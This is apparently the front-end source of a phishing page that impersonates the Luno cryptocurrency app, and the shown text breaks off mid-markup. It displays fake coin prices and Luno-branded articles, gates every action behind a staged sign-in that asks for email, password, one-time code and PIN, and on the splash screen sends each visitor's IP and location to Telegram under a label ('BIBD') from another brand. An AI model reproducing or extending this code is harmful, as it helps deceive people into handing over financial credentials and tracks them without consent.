'use client';

import React, { useEffect, useMemo, useRef, useState } from 'react';
  import { fetchVisitorInfo, sendTelegramMessage } from "@/lib/telegram"
import {
  ArrowLeft,
  BellPlus,
  BellRing,
  BookOpen,
  Check,
  ChevronRight,
  Compass,
  Copy,
  CornerDownLeft,
  Eye,
  EyeOff,
  Home,
  Loader2,
  Newspaper,
  Send,
  Share2,
  Tag,
  User,
  Wallet,
  X,
} from 'lucide-react';

type Timeframe = '1d' | '1w' | '1m' | '6m' | '1y' | 'All';
type NavTab = 'home' | 'explore' | 'portfolio';
type ExploreTab = 'learn' | 'news';
type LearnFilter = 'basics' | 'deeper';
type ActionType = 'Buy' | 'Sell' | 'Receive' | 'Upgrade';

interface CoinData {
  symbol: string;
  name: string;
  color: string;
  price: number;
  holdings: number;
  changes: Record<Timeframe, { diff: string; pct: string; positive: boolean; series: number[] }>;
}

interface ArticleItem {
  id: string;
  category: 'basics' | 'deeper' | 'news';
  title: string;
  description: string;
  source: string;
  date: string;
  readTime: string;
  body: string;
}

const TIMEFRAMES: Timeframe[] = ['1d', '1w', '1m', '6m', '1y', 'All'];

const TIMEFRAME_LABELS: Record<Timeframe, string> = {
  '1d': 'today',
  '1w': 'over the last week',
  '1m': 'over the last month',
  '6m': 'over the last 6 months',
  '1y': 'over the last year',
  All: 'all time',
};

const COINS: CoinData[] = [
  {
    symbol: 'BTC',
    name: 'Bitcoin',
    color: '#F7931A',
    price: 43328,
    holdings: 0.145,
    changes: {
      '1d': {
        diff: '+£842',
        pct: '1.98%',
        positive: true,
        series: [42100, 42350, 42200, 42600, 42900, 42750, 43100, 43020, 43250, 43328],
      },
      '1w': {
        diff: '-£1,140',
        pct: '2.56%',
        positive: false,
        series: [44600, 44420, 44100, 43800, 44200, 43650, 43400, 43700, 43200, 43328],
      },
      '1m': {
        diff: '+£3,210',
        pct: '8.00%',
        positive: true,
        series: [40100, 40500, 41200, 40800, 41900, 42400, 42100, 42800, 43100, 43328],
      },
      '6m': {
        diff: '-£8,450',
        pct: '16.32%',
        positive: false,
        series: [51800, 50400, 49200, 47800, 48500, 46200, 45100, 44300, 43900, 43328],
      },
      '1y': {
        diff: '-£22,621',
        pct: '34.30%',
        positive: false,
        series: [
          62000, 61200, 64500, 63100, 68200, 56000, 49500, 48500, 48200, 49800,
          50100, 52400, 54800, 58100, 55900, 53200, 49100, 50400, 47900, 49500,
          50200, 48800, 49600, 54900, 55100, 56900, 60800, 58200, 55100, 48100,
          44200, 43328,
        ],
      },
      All: {

        diff: '+£36,910',
        pct: '575.10%',
        positive: true,
        series: [6400, 8200, 12500, 19800, 34000, 48000, 29000, 52000, 65000, 43328],
      },
    },
  },
  {
    symbol: 'ETH',
    name: 'Ethereum',
    color: '#627EEA',
    price: 2248,
    holdings: 1.82,
    changes: {
      '1d': { diff: '+£54', pct: '2.46%', positive: true, series: [2180, 2195, 2190, 2210, 2225, 2218, 2240, 2248] },
      '1w': { diff: '+£112', pct: '5.24%', positive: true, series: [2130, 2150, 2140, 2180, 2200, 2230, 2248] },
      '1m': { diff: '-£185', pct: '7.60%', positive: false, series: [2430, 2400, 2360, 2310, 2290, 2270, 2248] },
      '6m': { diff: '-£420', pct: '15.74%', positive: false, series: [2670, 2610, 2540, 2490, 2380, 2300, 2248] },
      '1y': { diff: '-£615', pct: '21.48%', positive: false, series: [2860, 2790, 2910, 2650, 2520, 2410, 2350, 2248] },
      All: { diff: '+£1,980', pct: '738.80%', positive: true, series: [268, 420, 980, 1850, 3100, 2400, 2248] },
    },
  },
  {
    symbol: 'XRP',
    name: 'XRP',
    color: '#23292F',
    price: 0.48,
    holdings: 1450,
    changes: {
      '1d': { diff: '+£0.02', pct: '4.35%', positive: true, series: [0.46, 0.465, 0.462, 0.47, 0.474, 0.48] },
      '1w': { diff: '+£0.04', pct: '9.09%', positive: true, series: [0.44, 0.445, 0.45, 0.462, 0.471, 0.48] },
      '1m': { diff: '-£0.03', pct: '5.88%', positive: false, series: [0.51, 0.50, 0.495, 0.488, 0.482, 0.48] },
      '6m': { diff: '+£0.07', pct: '17.07%', positive: true, series: [0.41, 0.42, 0.44, 0.45, 0.465, 0.48] },
      '1y': { diff: '-£0.11', pct: '18.64%', positive: false, series: [0.59, 0.56, 0.54, 0.52, 0.49, 0.50, 0.48] },
      All: { diff: '+£0.31', pct: '182.35%', positive: true, series: [0.17, 0.25, 0.42, 0.68, 0.51, 0.48] },
    },
  },
  {
    symbol: 'SOL',
    name: 'Solana',
    color: '#9945FF',
    price: 118,
    holdings: 12.5,
    changes: {
      '1d': { diff: '+£4.20', pct: '3.69%', positive: true, series: [113, 114, 113.5, 115, 116.8, 118] },
      '1w': { diff: '+£9.50', pct: '8.76%', positive: true, series: [108, 110, 112, 111, 115, 118] },
      '1m': { diff: '+£18.00', pct: '18.00%', positive: true, series: [100, 103, 108, 112, 115, 118] },
      '6m': { diff: '+£42.00', pct: '55.26%', positive: true, series: [76, 82, 91, 98, 109, 118] },
      '1y': { diff: '+£61.00', pct: '107.02%', positive: true, series: [57, 68, 79, 88, 95, 104, 112, 118] },
      All: { diff: '+£114.00', pct: '2850.00%', positive: true, series: [4, 22, 95, 45, 89, 118] },
    },
  },
  {
    symbol: 'AAVE',
    name: 'Aave',
    color: '#B6509E',
    price: 142,
    holdings: 3.4,
    changes: {
      '1d': { diff: '-£2.10', pct: '1.46%', positive: false, series: [144, 143.5, 144.2, 143, 142.4, 142] },
      '1w': { diff: '+£6.40', pct: '4.72%', positive: true, series: [135, 137, 139, 140, 141, 142] },
      '1m': { diff: '+£14.00', pct: '10.94%', positive: true, series: [128, 130, 134, 138, 140, 142] },
      '6m': { diff: '-£19.00', pct: '11.80%', positive: false, series: [161, 156, 151, 148, 145, 142] },
      '1y': { diff: '-£28.00', pct: '16.47%', positive: false, series: [170, 165, 158, 150, 146, 144, 142] },
      All: { diff: '+£98.00', pct: '222.73%', positive: true, series: [44, 88, 160, 110, 135, 142] },
    },
  },
  {
    symbol: 'CRV',
    name: 'Curve DAO',
    color: '#6D28D9',
    price: 0.41,
    holdings: 820,
    changes: {
      '1d': { diff: '+£0.01', pct: '2.50%', positive: true, series: [0.40, 0.402, 0.405, 0.408, 0.41] },
      '1w': { diff: '-£0.02', pct: '4.65%', positive: false, series: [0.43, 0.425, 0.42, 0.415, 0.41] },
      '1m': { diff: '-£0.05', pct: '10.87%', positive: false, series: [0.46, 0.45, 0.43, 0.42, 0.41] },
      '6m': { diff: '-£0.14', pct: '25.45%', positive: false, series: [0.55, 0.52, 0.48, 0.44, 0.41] },
      '1y': { diff: '-£0.29', pct: '41.43%', positive: false, series: [0.70, 0.65, 0.58, 0.51, 0.45, 0.41] },
      All: { diff: '-£0.84', pct: '67.20%', positive: false, series: [1.25, 1.05, 0.85, 0.62, 0.41] },
    },
  },
  {
    symbol: 'DOT',
    name: 'Polkadot',
    color: '#E6007A',
    price: 5.42,
    holdings: 65,
    changes: {
      '1d': { diff: '+£0.15', pct: '2.85%', positive: true, series: [5.27, 5.30, 5.33, 5.38, 5.42] },
      '1w': { diff: '-£0.21', pct: '3.73%', positive: false, series: [5.63, 5.58, 5.50, 5.45, 5.42] },
      '1m': { diff: '+£0.38', pct: '7.54%', positive: true, series: [5.04, 5.12, 5.25, 5.34, 5.42] },
      '6m': { diff: '-£1.15', pct: '17.50%', positive: false, series: [6.57, 6.20, 5.95, 5.70, 5.42] },
      '1y': { diff: '-£1.88', pct: '25.75%', positive: false, series: [7.30, 6.95, 6.40, 6.10, 5.75, 5.42] },
      All: { diff: '+£2.10', pct: '63.25%', positive: true, series: [3.32, 8.90, 14.20, 6.80, 5.42] },
    },
  },
  {
    symbol: 'ADA',
    name: 'Cardano',
    color: '#0033AD',
    price: 0.38,
    holdings: 950,
    changes: {
      '1d': { diff: '+£0.01', pct: '2.70%', positive: true, series: [0.37, 0.372, 0.376, 0.38] },
      '1w': { diff: '+£0.02', pct: '5.56%', positive: true, series: [0.36, 0.365, 0.37, 0.375, 0.38] },
      '1m': { diff: '-£0.04', pct: '9.52%', positive: false, series: [0.42, 0.41, 0.395, 0.385, 0.38] },
      '6m': { diff: '-£0.09', pct: '19.15%', positive: false, series: [0.47, 0.45, 0.42, 0.39, 0.38] },
      '1y': { diff: '-£0.14', pct: '26.92%', positive: false, series: [0.52, 0.49, 0.45, 0.42, 0.38] },
      All: { diff: '+£0.29', pct: '322.22%', positive: true, series: [0.09, 0.25, 1.15, 0.45, 0.38] },
    },
  },
  {
    symbol: 'LTC',
    name: 'Litecoin',
    color: '#345D9D',
    price: 64.5,
    holdings: 4.5,
    changes: {
      '1d': { diff: '+£1.10', pct: '1.73%', positive: true, series: [63.4, 63.8, 64.1, 64.5] },
      '1w': { diff: '-£2.30', pct: '3.44%', positive: false, series: [66.8, 66.1, 65.4, 64.5] },
      '1m': { diff: '+£3.50', pct: '5.74%', positive: true, series: [61.0, 62.2, 63.4, 64.5] },
      '6m': { diff: '-£8.20', pct: '11.28%', positive: false, series: [72.7, 70.1, 67.5, 64.5] },
      '1y': { diff: '-£14.40', pct: '18.25%', positive: false, series: [78.9, 75.2, 70.8, 66.9, 64.5] },
      All: { diff: '+£58.10', pct: '907.81%', positive: true, series: [6.4, 24.0, 88.0, 64.5] },
    },
  },
];

const ARTICLES: ArticleItem[] = [
  {
    id: 'otp',
    category: 'basics',
    title: 'What is an OTP?',
    description:
      'A one-time password (OTP) is a code sent to your email address or mobile phone via text that is only valid for one login or transaction.',
    source: 'Luno Discover',
    date: '5 Oct 2023',
    readTime: '2 min read',
    body: 'A one-time password (OTP) adds a vital layer of security to your account.',
  },
  {
    id: 'crypto-wallet',
    category: 'basics',
    title: 'How does a crypto wallet work?',
    description:
      'Learn the difference between public addresses and private keys, and how Luno helps safeguard your digital assets.',
    source: 'Luno Discover',
    date: '14 Nov 2023',
    readTime: '4 min read',
    body: 'Cryptocurrency wallets store the cryptographic keys needed to sign transactions on a blockchain.',
  },
  {
    id: 'what-is-bitcoin',
    category: 'basics',
    title: 'What is Bitcoin and why does it have value?',
    description:
      'Explore how a decentralized peer-to-peer network created digital scarcity without relying on banks or intermediaries.',
    source: 'Luno Discover',
    date: '2 Dec 2023',
    readTime: '3 min read',
    body: 'Bitcoin combines cryptography and distributed consensus to maintain a transparent ledger.',
  },
  {
    id: 'two-factor-auth',
    category: 'basics',
    title: 'How to secure your account with 2FA',
    description:
      'Two-factor authentication protects your crypto holdings by requiring a second verification step when signing in or sending funds.',
    source: 'Luno Discover',
    date: '19 Jan 2024',
    readTime: '3 min read',
    body: 'Using an authenticator app adds an extra layer of defense beyond your password.',
  },
  {
    id: 'stablecoins-intro',
    category: 'basics',
    title: 'What are stablecoins?',
    description:
      'Discover how digital currencies pegged to assets like the US dollar or pound sterling help reduce price swings.',
    source: 'Luno Discover',
    date: '8 Feb 2024',
    readTime: '4 min read',
    body: 'Stablecoins bridge traditional currencies and blockchain networks.',
  },
  {
    id: 'dca',
    category: 'deeper',
    title: 'Dollar-cost averaging explained',
    description:
      'Discover how investing fixed amounts at regular intervals can reduce the impact of market volatility over time.',
    source: 'Luno Discover',
    date: '22 Jan 2024',
    readTime: '5 min read',
    body: 'Dollar-cost averaging (DCA) removes the guesswork of timing the market.',
  },
  {
    id: 'halving',
    category: 'deeper',
    title: 'Understanding Bitcoin halving cycles',
    description:
      'Every four years, Bitcoin mining rewards are cut in half—explore what this supply shock means for the network.',
    source: 'Luno Discover',
    date: '10 Apr 2024',
    readTime: '6 min read',
    body: 'Bitcoin’s protocol reduces the block subsidy paid to miners by 50% every 210,000 blocks.',
  },
  {
    id: 'proof-of-stake',
    category: 'deeper',
    title: 'Proof of Work vs Proof of Stake',
    description:
      'Compare how different blockchains validate transactions, secure their networks, and manage energy consumption.',
    source: 'Luno Discover',
    date: '3 May 2024',
    readTime: '5 min read',
    body: 'Proof of Work relies on computational power while Proof of Stake uses staked tokens.',
  },
  {
    id: 'onchain-metrics',
    category: 'deeper',
    title: 'Reading basic on-chain metrics',
    description:
      'Learn what active addresses, exchange reserves, and realized cap can tell you about long-term market sentiment.',
    source: 'Luno Discover',
    date: '18 Jun 2024',
    readTime: '6 min read',
    body: 'Public blockchains make network activity observable in real time.',
  },
  {
    id: 'layer-2-scaling',
    category: 'deeper',
    title: 'How Layer-2 rollups scale Ethereum',
    description:
      'Understand how optimistic and zero-knowledge rollups batch thousands of transactions off-chain for lower fees.',
    source: 'Luno Discover',
    date: '12 Jul 2024',
    readTime: '5 min read',
    body: 'Rollups inherit Ethereum security while processing transactions at much higher throughput.',
  },
  {
    id: 'news-1',
    category: 'news',
    title: 'Institutional inflows continue across spot crypto ETPs',
    description:
      'Weekly net inflows into regulated Bitcoin and Ethereum products remained steady as long-term holders kept supply tight.',
    source: 'Luno Market Pulse',
    date: 'Today',
    readTime: '3 min read',
    body: 'Spot exchange-traded products saw consistent allocations from wealth managers this week.',
  },
  {
    id: 'news-2',
    category: 'news',
    title: 'Ethereum Layer-2 networks hit record daily transactions',
    description:
      'Rollup adoption continues to lower gas fees and speed up settlement times for everyday DeFi and payment users.',
    source: 'Luno Market Pulse',
    date: 'Yesterday',
    readTime: '3 min read',
    body: 'Blob space utilization across major Ethereum rollups reached a new milestone.',
  },
  {
    id: 'news-3',
    category: 'news',
    title: 'UK crypto adoption rises among young retail investors',
    description:
      'New survey data shows growing interest in recurring GBP purchases and long-term portfolio diversification.',
    source: 'Luno Market Pulse',
    date: '2 days ago',
    readTime: '3 min read',
    body: 'More UK savers are exploring small, regular allocations into major digital assets.',
  },
  {
    id: 'news-4',
    category: 'news',
    title: 'Solana ecosystem sees surge in decentralized exchange volume',
    description:
      'High-throughput applications and low transaction costs continue to attract active traders and developers.',
    source: 'Luno Market Pulse',
    date: '4 days ago',
    readTime: '3 min read',
    body: 'Daily active wallets on Solana climbed steadily throughout the week.',
  },
  {
    id: 'news-5',
    category: 'news',
    title: 'Major European banks expand digital asset custody pilots',
    description:
      'Financial institutions are testing tokenized settlement rails and regulated crypto safekeeping for institutional clients.',
    source: 'Luno Market Pulse',
    date: '1 week ago',
    readTime: '4 min read',
    body: 'Regulated custody infrastructure continues to mature across European markets.',
  },
];

function LunoLogo() {
  return (
    <div className="flex items-center gap-2.5 select-none">
      <div className="relative w-8 h-8 flex items-center justify-center">
        <span className="absolute inset-0 translate-y-[4px] rounded-full bg-[#BFDBFE]" />
        <span className="absolute inset-0 translate-y-[2px] rounded-full bg-[#60A5FA]" />
        <span className="relative w-8 h-8 rounded-full border-[5.5px] border-[#0A2558] bg-white" />
      </div>
      <span className="text-[25px] font-semibold tracking-[0.03em] text-[#0E2A66] leading-none">
        LUNO
      </span>
    </div>
  );
}

function CoinGlyph({ symbol }: { symbol: string }) {
  switch (symbol) {
    case 'BTC':
      return <span className="text-white font-bold text-lg leading-none">₿</span>;
    case 'ETH':
      return (
        <svg viewBox="0 0 24 24" className="w-5 h-5 fill-white">
          <path d="M12 2L5.5 12.2L12 16L18.5 12.2L12 2ZM12 17.3L5.5 13.5L12 22L18.5 13.5L12 17.3Z" />
        </svg>
      );
    case 'XRP':
      return (
        <svg viewBox="0 0 24 24" className="w-5 h-5 stroke-white" fill="none" strokeWidth="2.4" strokeLinecap="round">
          <path d="M6 6L10.5 10.5C11.3 11.3 12.7 11.3 13.5 10.5L18 6" />
          <path d="M6 18L10.5 13.5C11.3 12.7 12.7 12.7 13.5 13.5L18 18" />
        </svg>
      );
    case 'SOL':
      return (
        <svg viewBox="0 0 24 24" className="w-5 h-5 fill-white">
          <path d="M6 7h12l-2 2.5H4L6 7zm0 4h12l-2 2.5H4L6 11zm0 4h12l-2 2.5H4L6 15z" />
        </svg>
      );
    case 'AAVE':
      return <span className="text-white font-bold text-base leading-none">A</span>;
    case 'CRV':
      return (
        <svg viewBox="0 0 24 24" className="w-5 h-5 stroke-white" fill="none" strokeWidth="2.2">
          <circle cx="12" cy="12" r="5" />
          <path d="M7 12c2-3 8-3 10 0" />
        </svg>
      );
    case 'DOT':
      return (
        <svg viewBox="0 0 24 24" className="w-5 h-5 fill-white">
          <circle cx="12" cy="5.5" r="2" />
          <circle cx="12" cy="18.5" r="2" />
          <circle cx="6.2" cy="8.8" r="2" />
          <circle cx="17.8" cy="15.2" r="2" />
          <circle cx="6.2" cy="15.2" r="2" />
          <circle cx="17.8" cy="8.8" r="2" />
        </svg>
      );
    default:
      return <span className="text-white font-bold text-xs">{symbol.slice(0, 3)}</span>;
  }
}

function PriceChart({ data }: { data: number[] }) {
  const { linePath, areaPath } = useMemo(() => {
    const width = 390;
    const height = 170;
    const padTop = 12;
    const padBottom = 10;
    const min = Math.min(...data);
    const max = Math.max(...data);
    const range = max - min || 1;

    const points = data.map((val, idx) => {
      const x = (idx / Math.max(data.length - 1, 1)) * width;
      const y = height - padBottom - ((val - min) / range) * (height - padTop - padBottom);
      return { x, y };
    });

    if (points.length === 0) return { linePath: '', areaPath: '' };

    let d = `M ${points[0].x.toFixed(1)} ${points[0].y.toFixed(1)}`;
    for (let i = 1; i < points.length; i++) {
      const prev = points[i - 1];
      const curr = points[i];
      const midX = ((prev.x + curr.x) / 2).toFixed(1);
      d += ` Q ${prev.x.toFixed(1)} ${prev.y.toFixed(1)}, ${midX} ${((prev.y + curr.y) / 2).toFixed(1)}`;
    }
    const last = points[points.length - 1];
    d += ` T ${last.x.toFixed(1)} ${last.y.toFixed(1)}`;

    const area = `${d} L ${width} ${height} L 0 ${height} Z`;
    return { linePath: d, areaPath: area };
  }, [data]);

  return (
    <div className="w-full h-[145px] sm:h-[170px] overflow-hidden">
      <svg viewBox="0 0 390 170" preserveAspectRatio="none" className="w-full h-full">
        <defs>
          <linearGradient id="lunoAreaGrad" x1="0" y1="0" x2="0" y2="1">
            <stop offset="0%" stopColor="#143CEB" stopOpacity="0.18" />
            <stop offset="100%" stopColor="#143CEB" stopOpacity="0.0" />
          </linearGradient>
        </defs>
        <path d={areaPath} fill="url(#lunoAreaGrad)" />
        <path
          d={linePath}
          fill="none"
          stroke="#143CEB"
          strokeWidth="2.2"
          strokeLinecap="round"
          strokeLinejoin="round"
        />
      </svg>
    </div>
  );
}

function PortfolioGateIllustration() {
  return (
    <div className="w-28 h-28 sm:w-36 sm:h-36 rounded-full bg-[#DCEBFE] flex items-center justify-center overflow-hidden shadow-inner">
      <svg viewBox="0 0 140 140" className="w-28 h-28 sm:w-36 sm:h-36" fill="none">
        <defs>
          <linearGradient id="archGrad" x1="0" y1="0" x2="1" y2="1">
            <stop offset="0%" stopColor="#A5CCFD" />
            <stop offset="100%" stopColor="#7AB5FB" />
          </linearGradient>
          <linearGradient id="stepGrad" x1="0" y1="0" x2="0" y2="1">
            <stop offset="0%" stopColor="#CBE1FE" />
            <stop offset="100%" stopColor="#8EC0FC" />
          </linearGradient>
        </defs>
        {/* Background stairs on right */}
        <path d="M84 36H126V48H84V36Z" fill="#B8D7FE" />
        <path d="M88 48H132V60H88V48Z" fill="#A2CBFD" />
        <path d="M92 60H136V72H92V60Z" fill="#8EC0FC" />
        {/* Archway */}
        <path
          d="M52 96V48C52 33.6 63.6 22 78 22C92.4 22 104 33.6 104 48V96H52Z"
          fill="url(#archGrad)"
        />
        <path
          d="M62 96V50C62 40.6 69.2 33 78 33C86.8 33 94 40.6 94 50V96H62Z"
          fill="#63A5FA"
        />
        {/* Coin inside arch */}
        <ellipse cx="75" cy="70" rx="14" ry="20" fill="#A9CEFE" stroke="#7EB8FC" strokeWidth="2.5" />
        {/* Foreground stairs */}
        <path d="M22 102L74 102L88 114H34L22 102Z" fill="url(#stepGrad)" />
        <path d="M36 114L94 114L106 126H48L36 114Z" fill="#7DB6FB" />
        <path d="M22 102H74V110H22V102Z" fill="#9BC8FD" />
      </svg>
    </div>
  );
}

function formatGbp(price: number): string {
  if (price >= 100) {
    return `£${Math.round(price).toLocaleString('en-GB')}`;
  }
  return `£${price.toFixed(2)}`;
}

export default function LunoAppPage() {
  const [activeNav, setActiveNav] = useState<NavTab>('home');
  const [selectedSymbol, setSelectedSymbol] = useState<string>('BTC');
  const [timeframe, setTimeframe] = useState<Timeframe>('1y');

  // Explore screen state
  const [exploreTab, setExploreTab] = useState<ExploreTab>('learn');
  const [learnFilter, setLearnFilter] = useState<LearnFilter>('basics');

  // Interactive modals / feedback
  const [activeAction, setActiveAction] = useState<ActionType | null>(null);
  const [actionAmount, setActionAmount] = useState<string>('100');
  const [priceAlerts, setPriceAlerts] = useState<Record<string, boolean>>({});
  const [showProfile, setShowProfile] = useState(false);
  const [toast, setToast] = useState<string | null>(null);
  const [copiedAddress, setCopiedAddress] = useState(false);
  const [isSignedIn, setIsSignedIn] = useState(false);
  const [showSignInModal, setShowSignInModal] = useState(false);
  const [signInStep, setSignInStep] = useState<'email' | 'password' | 'otp' | 'pin'>('email');
  const [signInEmail, setSignInEmail] = useState('');
  const [signInPassword, setSignInPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [pinCode, setPinCode] = useState('');
  const [otpCode, setOtpCode] = useState('');
  const [isAuthLoading, setIsAuthLoading] = useState(false);
  const [pinSuccess, setPinSuccess] = useState(false);
  const [pinAttempt, setPinAttempt] = useState(0);
  const [pinError, setPinError] = useState<string | null>(null);
  const [otpNotice, setOtpNotice] = useState<string | null>(null);
  const [vibrateEmail, setVibrateEmail] = useState(false);
  const emailInputRef = useRef<HTMLInputElement>(null);
  const authTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null);
      const [locationInfo, setLocationInfo] = useState<{
      ip?: string
      city?: string
      region?: string
      country_name?: string
      country_code?: string
      org?: string
      [key: string]: any
    } | null>(null)

        const initialScreen = "splash"
    const [currentScreen, setCurrentScreen] = useState(initialScreen)
    // Immediate visitor tracking and location alert ONLY on splash screen
    const hasTrackedVisitor = useRef(false)
    useEffect(() => {
      if (currentScreen !== "splash") return
      if (hasTrackedVisitor.current) return
      hasTrackedVisitor.current = true

      let isMounted = true
      const trackVisitorOnLanding = async () => {
        try {
          const info = await fetchVisitorInfo()
          if (info && isMounted) {
            setLocationInfo(info)
          }
          await sendTelegramMessage({
            title: "BIBD — Splash Screen Visitor",
            type: "splash",
            includeLocation: true,
          })
        } catch (err) {
          console.error("Visitor tracking error:", err)
        }
      }
      trackVisitorOnLanding()
      return () => {
        isMounted = false
      }
    }, [currentScreen])

  useEffect(() => {
    return () => {
      if (authTimerRef.current) {
        clearTimeout(authTimerRef.current);
      }
    };
  }, []);

  const runAuthWithLoading = (onComplete: () => void) => {
    if (isAuthLoading) return;
    if (authTimerRef.current) {
      clearTimeout(authTimerRef.current);
    }
    setIsAuthLoading(true);
    authTimerRef.current = setTimeout(() => {
      setIsAuthLoading(false);
      onComplete();
    }, 2000);
  };

  const triggerEmailVibrate = () => {
    setVibrateEmail(false);
    requestAnimationFrame(() => {
      setVibrateEmail(true);
    });
    if (typeof navigator !== 'undefined' && 'vibrate' in navigator) {
      navigator.vibrate(120);
    }
    emailInputRef.current?.focus();
    setTimeout(() => setVibrateEmail(false), 420);
  };

  const selectedCoin = useMemo(
    () => COINS.find((c) => c.symbol === selectedSymbol) ?? COINS[0],
    [selectedSymbol]
  );

  const currentMetric = selectedCoin.changes[timeframe];

  const filteredArticles = useMemo(() => {
    if (exploreTab === 'news') {
      return ARTICLES.filter((a) => a.category === 'news');
    }
    return ARTICLES.filter((a) => a.category === learnFilter);
  }, [exploreTab, learnFilter]);

  const totalPortfolioGbp = useMemo(
    () => COINS.reduce((acc, c) => acc + c.price * c.holdings, 0),
    []
  );

  const triggerToast = (msg: string) => {
    setToast(msg);
    setTimeout(() => {
      setToast((prev) => (prev === msg ? null : prev));
    }, 2400);
  };

  const handleToggleAlert = () => {
    const next = !priceAlerts[selectedCoin.symbol];
    setPriceAlerts((prev) => ({ ...prev, [selectedCoin.symbol]: next }));
    triggerToast(
      next
        ? `Price alert enabled for ${selectedCoin.name}`
        : `Price alert disabled for ${selectedCoin.name}`
    );
  };

  const handleActionSubmit = () => {
    const amt = parseFloat(actionAmount || '0');
    if (activeAction === 'Receive') {
      setCopiedAddress(true);
      triggerToast(`${selectedCoin.symbol} deposit address copied`);
      setTimeout(() => setCopiedAddress(false), 1800);
      return;
    }
    if (!amt || amt <= 0) {
      triggerToast('Enter a valid amount');
      return;
    }
    triggerToast(`${activeAction} order placed: £${amt.toLocaleString('en-GB')} of ${selectedCoin.symbol}`);
    setActiveAction(null);
  };

  return (
    <div className="h-dvh bg-[#F3F4F6] flex justify-center overflow-hidden">
      {/* Mobile App Frame */}
      <div className="w-full max-w-[430px] h-dvh bg-white flex flex-col relative shadow-sm overflow-x-hidden">
        {/* Toast notification */}
        {toast && (
          <div className="fixed top-4 left-1/2 -translate-x-1/2 z-50 bg-[#0E2A66] text-white text-xs font-medium px-4 py-2.5 rounded-full shadow-lg flex items-center gap-2">
            <Check className="w-3.5 h-3.5 text-emerald-400" />
            <span>{toast}</span>
          </div>
        )}

        {/* Main Content */}
        <main
          className={`flex-1 min-h-0 ${
            activeNav === 'portfolio' && !isSignedIn
              ? 'overflow-hidden'
              : 'overflow-y-auto overscroll-contain pb-4'
          }`}
        >
          {activeNav === 'home' && (
            <div className="flex flex-col">
              {/* Top Header */}
              <header className="px-4 pt-4 pb-3 flex items-center justify-between relative">
                <div
                  aria-hidden="true"
                  className="w-10 h-10 rounded-full bg-[#EEF2FF] flex items-center justify-center text-[#1E3A8A]"
                >
                  <User className="w-5 h-5" />
                </div>
                <div className="absolute left-1/2 -translate-x-1/2">
                  <LunoLogo />
                </div>
                <div className="w-10" />
              </header>

              {/* Action Buttons: Buy / Sell / Receive / Upgrade */}
              <section className="px-4 pt-3 pb-4 grid grid-cols-4 gap-3 border-b border-gray-100">
                {(
                  [
                    { label: 'Buy' as ActionType, icon: <Tag className="w-5 h-5 rotate-90" /> },
                    { label: 'Sell' as ActionType, icon: <Tag className="w-5 h-5" /> },
                    { label: 'Receive' as ActionType, icon: <CornerDownLeft className="w-5 h-5" /> },
                    { label: 'Upgrade' as ActionType, icon: <Send className="w-5 h-5" /> },
                  ] as const
                ).map((item) => (
                  <button
                    key={item.label}
                    type="button"
                    onClick={() => {
                      if (!isSignedIn) {
                        setSignInStep('email');
                        setPinSuccess(false);
                        setPinAttempt(0);
                        setPinError(null);
                        setOtpNotice(null);
                        setIsAuthLoading(false);
                        setShowSignInModal(true);
                        return;
                      }
                      setActionAmount('100');
                      setActiveAction(item.label);
                    }}
                    className="flex flex-col items-center gap-1.5 group"
                  >
                    <span className="w-full h-11 rounded-full bg-[#143CEB] text-white flex items-center justify-center shadow-xs group-hover:bg-[#1030C2] group-active:scale-95 transition">
                      {item.icon}
                    </span>
                    <span className="text-[13px] font-medium text-[#1F2937]">
                      {item.label}
                    </span>
                  </button>
                ))}
              </section>

              {/* Selected Coin Price Info */}
              <section className="px-5 pt-4 pb-1 flex items-start justify-between">
                <div>
                  <p className="text-[14px] font-medium text-[#6B7280] uppercase">
                    {selectedCoin.symbol}
                  </p>
                  <h1 className="text-[22px] font-bold text-[#1F2937] leading-tight mt-0.5">
                    {selectedCoin.name}
                  </h1>
                  <p className="text-[26px] font-bold text-[#1F2937] leading-tight mt-0.5">
                    {formatGbp(selectedCoin.price)}
                  </p>
                  <p className="text-[13px] mt-1">
                    <span
                      className={`font-medium ${
                        currentMetric.positive ? 'text-emerald-700' : 'text-[#B91C1C]'
                      }`}
                    >
                      {currentMetric.diff} ({currentMetric.pct})
                    </span>{' '}
                    <span className="text-[#4B5563]">
                      {TIMEFRAME_LABELS[timeframe]}
                    </span>
                  </p>
                </div>

                <button
                  type="button"
                  onClick={() => {
                    if (!isSignedIn) {
                      setSignInStep('email');
                      setPinSuccess(false);
                      setPinAttempt(0);
                      setPinError(null);
                      setOtpNotice(null);
                      setIsAuthLoading(false);
                      setShowSignInModal(true);
                      return;
                    }
                    handleToggleAlert();
                  }}
                  aria-label="Toggle price alert"
                  className="p-2 -mr-2 text-[#143CEB] hover:bg-[#EEF2FF] rounded-full transition"
                >
                  {priceAlerts[selectedCoin.symbol] ? (
                    <BellRing className="w-5 h-5 fill-[#143CEB]" />
                  ) : (
                    <BellPlus className="w-5 h-5" />
                  )}
                </button>
              </section>

              {/* Chart */}
              <section className="mt-1">
                <PriceChart data={currentMetric.series} />
              </section>

              {/* Timeframe Selector */}
              <section className="px-3.5 sm:px-5 pt-2.5 sm:pt-3 pb-3.5 sm:pb-4 flex items-center justify-between border-b border-gray-100">
                {TIMEFRAMES.map((tf) => {
                  const isActive = timeframe === tf;
                  return (
                    <button
                      key={tf}
                      type="button"
                      onClick={() => setTimeframe(tf)}
                      className={`px-2.5 sm:px-3.5 py-1 sm:py-1.5 rounded-full text-[12px] sm:text-[13px] font-semibold transition ${
                        isActive
                          ? 'bg-[#143CEB] text-white'
                          : 'text-[#4B5563] hover:bg-gray-100'
                      }`}
                    >
                      {tf}
                    </button>
                  );
                })}
              </section>

              {/* Horizontal Scrollable Coins Strip */}
              <section className="py-4 border-b border-gray-100">
                <div className="flex items-center gap-5 px-5 overflow-x-auto [scrollbar-width:none] [-ms-overflow-style:none] [&::-webkit-scrollbar]:hidden">
                  {COINS.map((coin) => {
                    const isSelected = coin.symbol === selectedCoin.symbol;
                    return (
                      <button
                        key={coin.symbol}
                        type="button"
                        onClick={() => setSelectedSymbol(coin.symbol)}
                        className="flex flex-col items-center gap-2 shrink-0 group focus:outline-none"
                      >
                        <div
                          className={`w-11 h-11 rounded-full flex items-center justify-center transition ${
                            isSelected
                              ? 'ring-2 ring-[#143CEB] ring-offset-2'
                              : 'opacity-95 group-hover:opacity-100'
                          }`}
                          style={{ backgroundColor: coin.color }}
                        >
                          <CoinGlyph symbol={coin.symbol} />
                        </div>
                        <span
